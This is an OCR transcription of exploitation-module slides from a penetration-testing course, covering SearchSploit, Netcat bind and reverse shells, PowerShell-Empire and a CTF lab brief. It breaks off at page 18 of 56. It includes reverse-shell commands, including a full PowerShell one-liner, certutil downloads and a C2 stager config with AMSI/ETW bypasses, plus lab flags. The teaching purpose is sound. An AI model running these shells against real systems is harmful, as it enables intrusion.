# 4.4 Host & Network Penetration Testing: Exploitation

| | |
| --- | --- |
| Source | `originals/module4.4.pdf` |
| Pages | 56 |
| Embedded screenshots | 131 |
| PDF producer | `Skia/PDF m152` (HeadlessChrome/152, letter) |
| Text layer | 3,349 characters — only the repeated deck title and page numbers |
| Method | `pdfimages -png -p` for the native captures, `pdftoppm -r 120` for page renders, then four piped OCR passes per image (grayscale psm 3 full frame, 40 % right-hand crop psm 6, R-channel psm 3, 2× upscale psm 6) plus a psm 3 pass over the page renders. Text recovered from OCR; values verified against the pixels where OCR was ambiguous. |
| Format | Markdown — `## PAGE n` per page, one `**[n]**` block per embedded screenshot in placement order |

Screenshot order within each page was verified against the PDF's own placement matrices (pypdf), not assumed from `pdfimages` order; the two agree on all 56 pages.

## Omitted (not learning content)

- Browser chrome: tab strips, address bars, bookmark bars, extension icons, GitHub navigation/buttons (p3, p12, p13, p15, p50–p56).
- Video player controls, progress bars and timestamps.
- Desktop panels, window title bars, terminal tab strips and clock widgets.
- INE branding and footer logos.
- Terminal progress rulers for `ftp` transfers and `certutil`, normalised to a single bar.
- Half-typed keystrokes and block cursors left at the end of captures (`Jj`, `§j`, `ff`, `Ij`, `_`).

## Corrections / reconstruction (page by page)

- **p3** — `1s -al` read as `ls -al`; host latency is `0.0000080s`; MAC `02:42:C0:08:5E:03`; banner is `SSH-2.0-OpenSSH_7.2p2`. The Packet Storm page is reduced to the advisory body, its tags/advisories/MD5 and the advisory text; site sidebar widgets (calendar, top authors) are dropped.
- **p4** — The `searchsploit -c` argument is `OpenSSH`, hidden under a selection highlight in the capture. The first line of block [2] is the tail of an earlier search that has scrolled off the top.
- **p5** — Search term `openssh` is shown selected; `searchsploit -t vsftpd` product names were also highlighted and are restored from the R-channel pass.
- **p6** — `i686-w64-mingw32-gcc` (OCR rendered the leading `i` as `1`); the `ls -al` block is re-joined from a columnar capture.
- **p8** — `certutil` command wraps after `nc.` in the terminal; it is printed as one line.
- **p10–p11** — Each frame contains two terminal panes; they are transcribed as separate left/right blocks. The `id` output on p10 wraps at the pane edge and is shown as one line.
- **p12** — The target address is `10.10.0.2` in both the command and the `(UNKNOWN)` line (OCR produced `10.10.6.2` in one pass).
- **p13** — The revshells.com payload is a single line; the IP/port in the `TCPClient` call is `10.10.10.10,1234`.
- **p14** — Every status marker in the Empire startup log is `[*]`; OCR read several as `[x]`. Confirmed from the pixels.
- **p15** — The Starkiller module list is rendered as Name/Language/Techniques; `Needs Admin`, `Opsec Safe` and `Background` are checkbox columns and are described rather than transcribed as glyphs.
- **p16** — `DefaultJitter` is `0`; `OutFile` is `Sharpire.exe`.
- **p18** — The Nmap capture starts mid-output; the command line and scan header are above the visible area. Host keys transcribed from the pixels.
- **p19** — `FLAG1{b2aab6f97eb74040b3191b1378916def}`. Block [3] is a mangled paste: `id` output runs into the `find`/`cat` lines and the `find` results appear after the next prompt; reproduced exactly.
- **p20** — `/etc/passwd` spacing normalised to the standard `name:x:uid:gid:gecos:home:shell` form.
- **p21** — `FLAG2{52bb5de13f584ecda3adc1e5e690968f}` (lower-case `f`; one OCR pass produced `F`).
- **p23** — `FLAG3{bbc62d940f0549bbb374544c78c0009f}`.
- **p24** — ED25519 fingerprint is `SHA256:wpzJ5EnXpFl5MXGxA0ySD1fWxXgqr7cqoAVKO+1DkzyY` (digit `5` in `wpzJ5`, digit `0` in `A0y`); `FLAG4{44dc33ca1636434c90c06cfd08666d95}`.
- **p25–p26** — Nmap `SF:` fingerprint lines are terminal-wrapped fragments of one long string; only the legible leading fragments are reproduced.
- **p27** — Payload is `windows/shell/reverse_tcp`; the FTP transfer bar is normalised.
- **p28** — The enum4linux `index:` rows continue from entries above the visible area; the user list is complete.
- **p29** — `set PASS_FILE` (underscore); the left/right panes are split into separate blocks.
- **p33** — The first NT hash in `leaked-hashes.txt` is reproduced exactly as displayed; it contains characters outside the hex range.
- **p34** — `b3ddea4b4b957f3e037af75cfe5317ad`; `FLAG2{5e41a53db11a46ce9b42e33a893848e1}`; hint is `david:omnitrix_9901`.
- **p35** — FTP `ls` dates are `06-13-24` / `11-24-26` as displayed.
- **p38** — The port table is reproduced as shown, including the `51/tcp ssh OpenSSH 4.7p1 Debian 8ubuntu1` row.
- **p39** — The wide `ls` listing is re-joined from its columns; `phpinfo.php` and `tikiwiki-old` wrap onto a second line in the capture.
- **p41** — `FLAG1{317e595b9c104366932471d668b2f466}`.
- **p43** — `netstat` tables re-joined from wide columns; `FLAG2{a4e2fae2d49b4586bb31cdfb3b7b91d6}` after entering `Letmein`.
- **p44** — `search smb enum user` results table re-joined; several `Disclosure Date` / `Check` cells are blank or contain a single letter in the source.
- **p46** — `FLAG3{4313af9b25004a7a9ed0e4e801a49e49}`.
- **p47** — `FLAG4{6683d37e686a41619603669a1e1854bb}`; `euid=0(root)` from the SUID `find` shell.
- **p51–p52** — The Shellter ASCII-art banner is replaced by a bracketed note; the interactive prompts are transcribed.
- **p53** — The Metasploit banner box is re-joined; the capture ends at the `SET LPORT:` prompt.
- **p55** — The PowerShell `dir` listing is re-joined from its columnar layout.

---
## PAGE 1

**[1]**

Course Topic Overview

- Introduction To Exploitation
- Vulnerability Scanning
- Searching For Exploits
- Fixing Exploits
- Bind & Reverse Shells
- Exploitation Frameworks
- Windows Exploitation
- Linux Exploitation
- AV Evasion & Obfuscation

## PAGE 2

**[1]**

Exploitation

- Exploitation consists of techniques and tools used by adversaries/penetration testers to gain an initial foothold on a target system or network.
- Successful exploitation will heavily depend on the nature and quality of information gathering and service enumeration performed on the target.
- We can only exploit a target if we know what is vulnerable - Unknown
- So far, we have covered exploitation of Windows & Linux systems both manually and automatically, however, we still need to get a clearer picture of the exploitation methodology and the tools and techniques involved in the process.

**[2]**

Banner Grabbing

- Banner grabbing is an information gathering technique used by penetration testers to enumerate information regarding the target operating system as well as the services that are running on its open ports.
- The primary objective of banner grabbing is to identify the service running on a specific port as well as the service version.
- Banner grabbing can be performed through various techniques:
  - Performing a service version detection scan with Nmap.
  - Connecting to the open port with Netcat.
  - Authenticating with the service (If the service supports authentication), for example; SSH, FTP, Telnet etc.

## PAGE 3

**[1]**

```text
root@attackdefense:~# ls -al /usr/share/nmap/scripts/ | grep banner
-rw-r--r-- 1 root root  6129 Jan  9  2019 banner.nse
root@attackdefense:~# nmap -sV --script=banner 192.8.94.3

Starting Nmap 7.70 ( https://nmap.org ) at 2022-01-18 23:09 UTC
Nmap scan report for target-1 (192.8.94.3)
Host is up (0.0000080s latency).
Not shown: 999 closed ports
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.2p2 Ubuntu 4ubuntu2.6 (Ubuntu Linux; protocol 2.0)
|_banner: SSH-2.0-OpenSSH_7.2p2 Ubuntu-4ubuntu2.6
MAC Address: 02:42:C0:08:5E:03 (Unknown)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

**[2]**

`https://packetstormsecurity.com/files/165616/Ubuntu-Security-Notice-USN-5233-2.html`

Ubuntu Security Notice USN-5233-2

Authored by Ubuntu | Site security.ubuntu.com

Posted Jan 19, 2022

Ubuntu Security Notice 5233-2 - USN-5233-1 fixed a vulnerability in ClamAV. This update provides the corresponding update for Ubuntu 14.04 ESM and Ubuntu 16.04 ESM. It was discovered that ClamAV incorrectly handled memory when the CL_SCAN_GENERAL_COLLECT_METADATA scan option was enabled. A remote attacker could possibly use this issue to cause ClamAV to crash, resulting in a denial of service.

- tags | advisory, remote, denial of service
- systems | linux, ubuntu
- advisories | CVE-2022-20698
- MD5 | f0f407e03474205e9889824bb5c1056b

Download | Favorite | View

Related Files

Share This

Change Mirror | Download

```text
===================================================================
Ubuntu Security Notice USN-5233-2
January 19, 2022

clamav vulnerability
===================================================================
A security issue affects these releases of Ubuntu and its derivatives:

- Ubuntu 16.04 ESM
- Ubuntu 14.04 ESM

Summary:

ClamAV could be made to crash if it opened a specially crafted file.
```

[screenshot ends here]

## PAGE 4

**[1]**

SearchSploit

- In certain cases, you may not have access to online exploits and as a result, you must be able to use the exploit sources available locally/offline.
- The entire Exploit-db database of exploits comes pre-packaged with Kali Linux, consequently providing you with all exploits locally.
- The Exploit-db offline database of exploits can be accessed and queried with a tool called SearchSploit.

**[2]**

```text
vsftpd 3.0.3 - Remote Denial of Service                    | multiple/remote/49719.py

Shellcodes: No Results

kali@kali ~/Desktop/Exploits                             [18:50:10]
> $ searchsploit vsftpd 2.3.4
-------------------------------------------------------------------------------- -----
 Exploit Title                                          |  Path
-------------------------------------------------------------------------------- -----
vsftpd 2.3.4 - Backdoor Command Execution                | unix/remote/49757.py
vsftpd 2.3.4 - Backdoor Command Execution (Metasploit)   | unix/remote/17491.rb
-------------------------------------------------------------------------------- -----

Shellcodes: No Results

kali@kali ~/Desktop/Exploits                             [18:50:21]
> $ pwd
/home/kali/Desktop/Exploits

kali@kali ~/Desktop/Exploits                             [18:51:12]
> $ searchsploit -m 49757
  Exploit: vsftpd 2.3.4 - Backdoor Command Execution
      URL: https://www.exploit-db.com/exploits/49757
     Path: /usr/share/exploitdb/exploits/unix/remote/49757.py
File Type: Python script, ASCII text executable

Copied to: /home/kali/Desktop/Exploits/49757.py


kali@kali ~/Desktop/Exploits                             [18:51:50]
> $
```

The first line is the tail of a previous search that has scrolled off the top of the terminal window.

**[3]**

```text
> $ searchsploit
> $ searchsploit -c OpenSSH
---------------------------------------------------------------------------------- ------
 Exploit Title                                                                    |  Path
---------------------------------------------------------------------------------- ------
Debian OpenSSH - (Authenticated) Remote SELinux Privilege Escalation              | linux/remote/6094.txt
Dropbear / OpenSSH Server - 'MAX_UNAUTH_CLIENTS' Denial of Service                | multiple/dos/1572.pl
FreeBSD OpenSSH 3.5p1 - Remote Command Execution                                   | freebsd/remote/17462.txt
Novell Netware 6.5 - OpenSSH Remote Stack Overflow                                 | novell/dos/14866.txt
OpenSSH 1.2 - '.scp' File Create/Overwrite                                        | linux/remote/20253.sh
OpenSSH 2.3 < 7.7 - Username Enumeration                                          | linux/remote/45233.py
OpenSSH 2.3 < 7.7 - Username Enumeration (PoC)                                    | linux/remote/45210.py
OpenSSH 2.x/3.0.1/3.0.2 - Channel Code Off-by-One                                 | unix/remote/21314.txt
```

The search term `OpenSSH` is shown selected in the terminal.

## PAGE 5

**[1]**

```text
kali@kali ~/Desktop/Exploits                             [18:53:21]
> $ searchsploit -c openssh
-------------------------------------------------------------------------------- ------
 Exploit Title                                                                  |  Path
-------------------------------------------------------------------------------- ------
glibc-2.2 / openssh-2.3.0p1 / glibc 2.1.9x - File Read                          | linux/local/258.sh
-------------------------------------------------------------------------------- ------

Shellcodes: No Results
```

The search term `openssh` is highlighted in the result row.

**[2]**

```text
> $ searchsploit -t vsftpd
--------------------------------------------------------------------------------- ------
 Exploit Title                                                                   |  Path
--------------------------------------------------------------------------------- ------
vsftpd 2.0.5 - 'CWD' (Authenticated) Remote Memory Consumption                   | linux/dos/5814.pl
vsftpd 2.0.5 - 'deny_file' Option Remote Denial of Service (1)                   | windows/dos/31818.sh
vsftpd 2.0.5 - 'deny_file' Option Remote Denial of Service (2)                   | windows/dos/31819.pl
vsftpd 2.3.2 - Denial of Service                                                 | linux/dos/16270.c
vsftpd 2.3.4 - Backdoor Command Execution                                        | unix/remote/49757.py
vsftpd 2.3.4 - Backdoor Command Execution (Metasploit)                           | unix/remote/17491.rb
vsftpd 3.0.3 - Remote Denial of Service                                          | multiple/remote/49719.py
--------------------------------------------------------------------------------- ------
```

**[3]**

```text
> $ searchsploit remote windows smb | grep -e "EternalBlue"
Microsoft Windows 7/2008 R2 - 'EternalBlue' SMB Remote Code Execution (MS17-010)     | windows/remote/42031.py
Microsoft Windows 7/8.1/2008 R2/2012 R2/2016 R2 - 'EternalBlue' SMB Remote Code Exec | windows/remote/42315.py
Microsoft Windows 8/8.1/2012 R2 (x64) - 'EternalBlue' SMB Remote Code Execution (MS1 | windows_x86-64/remote/42030.py

kali@kali ~/Desktop/Exploits                             [19:07:46]
> $ searchsploit remote windows smb -w | grep -e "EternalBlue"
Microsoft Windows 7/2008 R2 - 'EternalBlue' SMB Remote Code Execution (MS | https://www.exploit-db.com/exploits/42031
Microsoft Windows 7/8.1/2008 R2/2012 R2/2016 R2 - 'EternalBlue' SMB Remot | https://www.exploit-db.com/exploits/42315
Microsoft Windows 8/8.1/2012 R2 (x64) - 'EternalBlue' SMB Remote Code Exe | https://www.exploit-db.com/exploits/42030
```

The right-hand columns are clipped by the terminal window width.

**[4]**

Cross-Compiling Exploits

- In certain cases, exploit code will be developed in C/C++/C#, as a result, you will need to compile the exploit code in to a PE (Portable Executable) or binary.
- Cross-Compiling is the process of compiling code for a platform other than the one performing the compilation.
- As a penetration tester, you will need to have the skills necessary to compile exploit code developed in C.

**[5]**

```text
> $ sudo apt-get install mingw-w64
```

## PAGE 6

**[1]**

```text
> $ sudo apt-get install gcc
```

**[2]**

```text
> $ i686-w64-mingw32-gcc 9303.c -o exploit

kali@kali ~/Desktop/Exploits
> $ ls
9303.c  exploit.exe

kali@kali ~/Desktop/Exploits
> $ rm exploit.exe

kali@kali ~/Desktop/Exploits
> $ i686-w64-mingw32-gcc 9303.c -o exploit -lws2_32

kali@kali ~/Desktop/Exploits
> $ ls -al
total 252
drwxr-xr-x  2 kali kali   4096 Jan 20 20:42 .
drwxr-xr-x 23 kali kali   4096 Jan 20 16:52 ..
-rw-r--r--  1 kali kali   1836 Jan 20 20:21 9303.c
-rwxr-xr-x  1 kali kali 243236 Jan 20 20:42 exploit.exe

kali@kali ~/Desktop/Exploits
> $ rm exploit.exe

kali@kali ~/Desktop/Exploits
> $
```

**[3]**

```text
kali@kali ~/Desktop/Exploits
> $ gcc -pthread 40839.c -o exploit -lcrypt
```

## PAGE 7

**[1]**

Netcat

- Netcat (Aka TCP/IP Swiss Army Knife) is a networking utility used to read and write data to network connections using TCP or UDP.
- Netcat is available for both *NIX and Windows operating systems, consequently making it extremely useful for cross-platform engagements.
- Netcat utilizes a client-server communication architecture with two modes:
  - Client mode - Netcat can be used in client mode to connect to any TCP/UDP port as well as a Netcat listener (server).
  - Server mode - Netcat can be used to listen for connections from clients on a specific port.
- Netcat can be used by penetration testers to perform the following functionality:
  - Banner Grabbing
  - Port Scanning
  - Transferring Files
  - Bind/Reverse Shells

**[2]**

```text
-o, --output <filename>       Dump session data to a file
-x, --hex-dump <filename>     Dump session data as hex to a file
-i, --idle-timeout <time>     Idle read/write timeout
-p, --source-port port        Specify source port to use
-s, --source addr             Specify source address to use (doesn't affect -l)
-l, --listen                  Bind and listen for incoming connections
-k, --keep-open               Accept multiple connections in listen mode
-n, --nodns                   Do not resolve hostnames via DNS
-t, --telnet                  Answer Telnet negotiations
-u, --udp                     Use UDP instead of default TCP
  --sctp                      Use SCTP instead of default TCP
-v, --verbose                 Set verbosity level (can be used several times)
-w, --wait <time>             Connect timeout
-z                            Zero-I/O mode, report connection status only
  --append-output             Append rather than clobber specified output files
  --send-only                 Only send data, ignoring received; quit on EOF
  --recv-only                 Only receive data, never send anything
  --no-shutdown               Continue half-duplex when receiving EOF on stdin
  --allow                     Allow only given hosts to connect to Ncat
  --allowfile                 A file of hosts allowed to connect to Ncat
  --deny                      Deny given hosts from connecting to Ncat
```

The capture sits in an `LXTerminal` window on the attacker machine; the help output is scrolled to this section.

## PAGE 8

**[1]**

```text
root@attackdefense:~# nc -nv 10.4.20.244 21
Ncat: Version 7.80 ( https://nmap.org/ncat )
Ncat: Connection refused.
root@attackdefense:~# nc -nv 10.4.20.244 22
Ncat: Version 7.80 ( https://nmap.org/ncat )
Ncat: Connection refused.
root@attackdefense:~# nc -nvu 10.4.20.244 139
Ncat: Version 7.80 ( https://nmap.org/ncat )
Ncat: Connected to 10.4.20.244:139.

root@attackdefense:~# nc -nvu 10.4.20.244 445
Ncat: Version 7.80 ( https://nmap.org/ncat )
Ncat: Connected to 10.4.20.244:445.

root@attackdefense:~# nc -nvu 10.4.20.244 161
Ncat: Version 7.80 ( https://nmap.org/ncat )
Ncat: Connected to 10.4.20.244:161.
```

**[2]**

```text
C:\Users\Administrator\Desktop>certutil -urlcache -f http://10.10.3.3/nc.exe nc.exe
****  Online  ****
CertUtil: -URLCache command completed successfully.
```

The command wraps after `nc.` in the terminal window.

**[3]**

```text
root@attackdefense:/usr/share/windows-binaries# python -m SimpleHTTPServer 80
Serving HTTP on 0.0.0.0 port 80 ...
10.4.20.244 - - [22/Jan/2022 03:06:27] "GET /nc.exe HTTP/1.1" 200 -
10.4.20.244 - - [22/Jan/2022 03:06:27] "GET /nc.exe HTTP/1.1" 200 -
```

**[4]**

```text
root@attackdefense:~/Desktop# nc -nvlp 1234
Ncat: Version 7.80 ( https://nmap.org/ncat )
Ncat: Listening on :::1234
Ncat: Listening on 0.0.0.0:1234
```

## PAGE 9

**[1]**

```text
root@attackdefense:~/Desktop# nc -nvlp 1234
Ncat: Version 7.80 ( https://nmap.org/ncat )
Ncat: Listening on :::1234
Ncat: Listening on 0.0.0.0:1234
Ncat: Connection from 10.4.20.244.
Ncat: Connection from 10.4.20.244:49268.
Hello
netcat is awesome
```

**[2]**

```text
C:\Users\Administrator\Desktop>nc.exe -nv 10.10.3.3 1234
(UNKNOWN) [10.10.3.3] 1234 (?) open
Hello
netcat is awesome
C:\Users\Administrator\Desktop>
```

**[3]**

```text
root@attackdefense:~/Desktop# vim test.txt
root@attackdefense:~/Desktop# nc -nv 10.4.20.244 1234 < test.txt
Ncat: Version 7.80 ( https://nmap.org/ncat )
Ncat: Connected to 10.4.20.244:1234.
Ncat: 38 bytes sent, 0 bytes received in 0.03 seconds.
```

**[4]**

```text
C:\Users\Administrator\Desktop>nc.exe -nvlp 1234 > test.txt
listening on [any] 1234 ...
connect to [10.4.20.244] from (UNKNOWN) [10.10.3.3] 42918
C:\Users\Administrator\Desktop>
```

## PAGE 10

**[1]**

Two terminal panes side by side on a macOS host.

Left pane (listener):

```text
nc -lvnp 9999 -e "bash -i"
Connection from 127.0.0.1:57760
```

Right pane (client):

```text
nc -vn 127.0.0.1 9999
127.0.0.1 9999 (distinct) open
bash-5.3$
```

**[2]**

Left pane:

```text
nc -lvnp 9999
Connection from 127.0.0.1:57764
bash-5.3$ whoami
aniketpandey
bash-5.3$ id
uid=501(aniketpandey) gid=20(staff) groups=20(staff),12(everyone),61(localaccounts),79(_appserverusr),80(admin),81(_appserveradm),98(_lpadmin),101(access_bpf),701(com.apple.sharepoint.group.1),704(com.apple.sharepoint.group.4),33(_appstore),100(_lpoperator),204(_developer),250(_analyticsusers),395(com.apple.access_ftp),398(com.apple.access_screensharing),399(com.apple.access_ssh),400(com.apple.access_remote_ae),703(com.apple.sharepoint.group.3)
bash-5.3$
```

Right pane:

```text
nc -vn 127.0.0.1 -e "bash -i"
Error: No ports specified for connection

nc -vn 127.0.0.1 9999 -e "bash -i"
127.0.0.1 9999 (distinct) open
whoami
```

The `id` output wraps at the pane edge in the capture; it is shown here as one line.

**[3]**

Bind Shells

- A bind shell is a type of remote shell where the attacker connects directly to a listener on the target system, consequently allowing for execution of commands on the target system.
- A Netcat listener can be setup to execute a specific executable like cmd.exe or /bin/bash when a client connects to the listener.

```text
                BIND SHELL

  Netcat Client                          Netcat Listener

     Attacker                                 Target
```

**[4]**

```text
C:\Users\Administrator\Downloads>nc.exe -nvlp 1234 -e cmd.exe
listening on [any] 1234 ...
connect to [10.4.21.221] from (UNKNOWN) [10.10.3.2] 51528
C:\Users\Administrator\Downloads>
```

## PAGE 11

**[1]**

```text
root@attackdefense:~# nc -nv 10.4.21.221 1234
Ncat: Version 7.80 ( https://nmap.org/ncat )
Ncat: Connected to 10.4.21.221:1234.

Microsoft Windows [Version 6.3.9600]
(c) 2013 Microsoft Corporation. All rights reserved.

C:\Users\Administrator\Downloads>whoami
whoami
win-omcnbkr66mn\administrator

C:\Users\Administrator\Downloads>
```

**[2]**

Reverse Shells

- A reverse shell is a type of remote shell where the target connects directly to a listener on the attacker's system, consequently allowing for execution of commands on the target system.

```text
               REVERSE SHELL

  Netcat Listener                        Netcat Client

     Attacker                                 Target

  Target connects to Netcat listener on Attacker system
```

**[3]**

```text
root@attackdefense:~# nc -nv 10.10.0.2 1234 -e /bin/bash
Ncat: Version 7.80 ( https://nmap.org/ncat )
Ncat: Connected to 10.10.0.2:1234.
```

## PAGE 12

**[1]**

```text
C:\Users\Administrator\Desktop>nc.exe -nv 10.10.0.2 1234 -e cmd.exe
(UNKNOWN) [10.10.0.2] 1234 (?) open
select fuxored: NOTSOCK
```

**[2]**

`swisskyrepo / PayloadsAllTheThings` — `PayloadsAllTheThings / Methodology and Resources / Reverse Shell Cheatsheet.md`

`NirLevy98 Delete unused imports`

`582 lines (438 sloc)  22 KB`

Reverse Shell Cheat Sheet

Summary

- Reverse Shell
  - Awk
  - Automatic Reverse Shell Generator
  - Bash TCP

[screenshot ends here]

## PAGE 13

**[1]**

`https://www.revshells.com/`

Reverse Shell Generator

- IP & Port: `IP 10.10.10.10` `Port 1234` `+1`
- Listener: `nc -lvnp 1234` — Type `nc` — Copy — Advanced
- Tabs: Reverse | Bind | MSFVenom
- OS: All — Show Advanced
- Shell list: Bash -i, Bash 196, Bash read line, Bash 5, Bash udp, nc mkfifo, nc -e …

```text
powershell -nop -c "$client = New-Object System.Net.Sockets.TCPClient('10.10.10.10',1234);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
```

**[2]**

PowerShell-Empire

- PowerShell-Empire (Aka Empire) is a pure PowerShell exploitation/post-exploitation framework built on cryptological-secure communications and flexible architecture.
- Empire implements the ability to run PowerShell agents without needing powershell.exe, rapidly deployable post-exploitation modules ranging from keyloggers to Mimikatz, and adaptable communications to evade network detection, all wrapped up in a usability-focused framework.
- PowerShell Empire recently received an update and is now officially support and maintained by Kali Linux, more information regarding the update can be found here:

`https://www.kali.org/blog/empire-starkiller/`

## PAGE 14

**[1]**

Starkiller

- In addition to being updated and modernized, BC Security, the company responsible for maintaining the Empire has also developed a companion to Empire called Starkiller.
- Starkiller is a GUI Frontend for the Powershell Empire. It is an Electron application written in VueJS and provides users with an intuitive way of interacting with Empire.
- In order to get an understanding of how Empire works and the components that make up the framework, I would recommend going through the official documentation which can be found here: `https://www.powershellempire.com/`
- PowerShell-Empire & Starkiller are both available as packages in the Kali Linux repositories.

**[2]**

```text
kali@kali:~$ sudo powershell-empire server
[*] Loading default config
[*] Loading stagers from: /usr/share/powershell-empire/empire/server/stagers/
[*] Loading modules from: /usr/share/powershell-empire/empire/server/modules/
[*] Loading listeners from: /usr/share/powershell-empire/empire/server/listeners/
[*] Loading malleable profiles from: /usr/share/powershell-empire/empire/server/data/profiles
[*] Searching for plugins at /usr/share/powershell-empire/empire/server/plugins/
[*] Initializing plugin...
[*] Doing custom initialization...
[*] Loading Empire C# server plugin
[*] Registering plugin with menu...
[*] Initializing plugin...
[*] Doing custom initialization...
[*] Loading websockify server plugin
[*] Registering plugin with menu...
[*] Initializing plugin...
[*] Doing custom initialization...
[*] Loading Empire reverseshell server plugin
[*] Registering plugin with menu...
[*] Empire starting up...
[*] Starting Empire RESTful API on 0.0.0.0:1337
[*] Starting Empire SocketIO on 0.0.0.0:5000
[*] Testing APIs
[+] Empire RESTful API successfully started
[+] Empire SocketIO successfully started
[*] Cleaning up test user
[+] Plugin csharpserver ran successfully!
[*] Compiler ready
Server >
```

**[3]**

```text
:~$ sudo powershell-empire client
```

## PAGE 15

**[1]**

```text
(Empire) > listeners

Listeners List

(Empire: ) > agents

(Empire: )>
```

**[2]**

Starkiller — Modules

| Name | Language | Techniques |
| --- | --- | --- |
| external/generate_agent | powershell | T1214, T1008 |
| csharp/SharpSC/SharpSC | csharp | |
| csharp/GhostPack/Rubeus | csharp | |
| csharp/GhostPack/SharpDPAPI | csharp | |
| csharp/GhostPack/SharpUp | csharp | |
| csharp/GhostPack/SharpDump | csharp | |
| csharp/GhostPack/Seatbelt | csharp | |
| csharp/GhostPack/SharpWMI | csharp | |
| csharp/SharpSploit.LateralMovement/WMIGrunt | csharp | |
| csharp/SharpSploit.LateralMovement/WMICommand | csharp | |
| csharp/SharpSploit.LateralMovement/PowerShellRemotingGrunt | csharp | |
| csharp/SharpSploit.LateralMovement/PowerShellRemotingCommand | csharp | |
| csharp/SharpSploit.LateralMovement/DCOMGrunt | csharp | |
| csharp/SharpSploit.LateralMovement/DCOMCommand | csharp | |
| csharp/SharpSploit.Persistence/PersistStartup | csharp | |
| csharp/SharpSploit.Persistence/PersistCOMHijack | csharp | |
| csharp/SharpSploit.Persistence/PersistWMI | csharp | |
| csharp/SharpSploit.Persistence/PersistAutorun | csharp | |
| csharp/DotNetCore/ListDirectory | csharp | |
| csharp/DotNetCore/Assembly | csharp | |
| csharp/DotNetCore/ShellCmd | csharp | |
| csharp/DotNetCore/Shell | csharp | |
| csharp/DotNetCore/WhoAmI | csharp | |
| csharp/DotNetCore/ChangeDirectory | csharp | |
| csharp/DotNetCore/ReadTextFile | csharp | |
| csharp/DotNetCore/CreateDirectory | csharp | |

The `Needs Admin`, `Opsec Safe` and `Background` columns are checkboxes; only `external/generate_agent` has `Opsec Safe` and `Background` ticked, and no row has `Needs Admin` ticked. The list is cut off at the bottom of the window.

`Copyright (c) 2021 BC Security | Starkiller | Empire | Sponsor for extra features | Exclusively released for Kali Linux`

## PAGE 16

**[1]**

Starkiller — `Listeners / New`

| Field | Value | Help text |
| --- | --- | --- |
| Type | http | |
| Name | http | Name for the listener. |
| Host | http://10.10.10.5 | Hostname/IP for staging. |
| Port | 1335 | Port for the listener. |
| BindIP | 0.0.0.0 | The IP to bind to on the control server. |
| DefaultDelay | 5 | Agent delay/reach back interval (in seconds). |
| DefaultJitter | 0 | Jitter in agent reachback interval (0.0-1.0). |
| DefaultLostLimit | 60 | Number of missed checkins before exiting |
| DefaultProfile | /admin/get.php,/news.php,/login/process.php\|Mozilla/5.0 (Windows NT 6.1; WOW64; Trident/7.0; rv:11.0) like Gecko | Default communication profile for the agent. |
| Headers | Server:Microsoft-IIS/7.5 | Headers for the control server. |

`SUBMIT`

**[2]**

Starkiller — `Stagers / windows/csharp_exe`

New Stager

- Author: @Cx01N, @hubbli3

| Field | Value | Help text |
| --- | --- | --- |
| Type | windows/csharp_exe | |
| StarkillerName | windows/csharp_exe | A name only stored client side in Starkiller |
| Listener | http | Listener to use. |
| Language | csharp | Language of the stager to generate (powershell, csharp). |
| DotNetVersion | net40 | Language of the stager to generate(powershell, csharp). |
| OutFile | Sharpire.exe | Filename that should be used for the generated output. |

Optional Fields

- Bypasses: `mattifestation` `etw` — Bypasses as a space separated list to be prepended to the launcher
- Obfuscate (unchecked) — Switch. Obfuscate the launcher powershell code, uses the ObfuscateCommand for obfuscation types. For powershell only.

`SUBMIT`

## PAGE 17

**[1]**

```text
:~$ cd Downloads/
:~/Downloads$ ls
stager.exe
:~/Downloads$ sudo python -m SimpleHTTPServer 80
[sudo] password for kali:
sudo: python: command not found
:~/Downloads$ sudo python3 -m http.server 80
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
```

**[2]**

Starkiller — `Agents / Win7` — `FILE BROWSER`

```text
ALL USERS
  DEFAULT
  DEFAULT USER
    DESKTOP.INI
  PUBLIC
  WIN7
    APPDATA
    APPLICATION DATA
    CONTACTS
    COOKIES
    DESKTOP
      DESKTOP.INI
      STAGER.EXE
    DOCUMENTS
    DOWNLOADS
    FAVORITES
    LINKS
    LOCAL SETTINGS
    MUSIC
    MY DOCUMENTS
```

Tabs: INTERACT | FILE BROWSER | TASKS | VIEW

## PAGE 18

**[1]**

Host & Network Penetration Testing: Exploitation CTF 1

Lab Environment

Two Linux machines are accessible at target1.ine.local and target2.ine.local. Identify the application and service running on these machines, and capture the flags. The flag is an md5 hash format.

- Flag 1: Identify and exploit the vulnerable web application running on target1.ine.local and retrieve the flag from the root directory. The credentials admin:password1 may be useful.
- Flag 2: Further, identify and compromise an insecure system user on target1.ine.local.
- Flag 3: Identify and exploit the vulnerable plugin used by the web application running on target2.ine.local and retrieve the flag3.txt file from the root directory.
- Flag 4: Further, identify and compromise a system user requiring no authentication on target2.ine.local.

The following wordlists will be useful:

- `/usr/share/nmap/nselib/data/wp-plugins.lst`
- `/usr/share/metasploit-framework/data/wordlists/unix_passwords.txt`

Tools

- Nmap
- Hydra
- Dirb
- Python3
- Metasploit

ACTIVITY STATUS: UNSTARTED

0 of 4 flags captured

| Task | Answer |
| --- | --- |
| Identify and exploit the vulnerable web application running on target1.ine.local and retrieve the flag from the root directory. The credentials admin:password1 may be useful. | Your answer |
| Further, identify and compromise an insecure system user on target1.ine.local. | Your answer |
| Identify and exploit the vulnerable plugin used by the web application running on target2.ine.local and retrieve the flag3.txt file from the root directory. | Your answer |
| Further, identify and compromise a system user requiring no authentication on target2.ine.local. | Your answer |

**[2]**

```text
Host is up (0.000050s latency).
Not shown: 65533 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.11 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   3072 21:24:4c:9e:7b:6b:7f:b9:ff:35:fd:b7:72:e9:b3:c2 (RSA)
|   256 32:b1:fc:9d:50:e4:3c:28:ee:18:16:2f:73:91:0a:13 (ECDSA)
